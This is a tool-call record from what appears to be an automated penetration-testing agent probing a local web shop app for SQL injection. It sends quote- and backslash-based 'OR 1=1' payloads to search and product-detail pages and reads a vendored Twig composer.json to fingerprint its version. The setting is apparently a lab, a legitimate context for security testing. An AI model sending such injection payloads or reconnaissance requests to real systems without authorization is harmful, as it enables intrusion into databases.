# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_backslash_quote","params":{"form":{"search":"\\' OR 1=1-- -"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"反斜杠+引号 payload 测试 SQLite 转义边界","tool_name":"do_http_request"},{"identifier":"search_doublequote","params":{"form":{"search":"\" OR 1=1-- -"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"双引号 payload 测试不同引号类型","tool_name":"do_http_request"},{"identifier":"detail_backslash","params":{"query":{"id":"1\\"},"timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"详情页反斜杠边界探测","tool_name":"do_http_request"},{"identifier":"get_twig_composer","params":{"max-body-size":2000,"timeout":10,"url":"http://127.0.0.1:8081/vendor/twig/twig/composer.json"},"reason":"读取 Twig composer.json 确认版本","tool_name":"do_http_request"}],"identifier":"sqlite_addslashes_probe"}
```

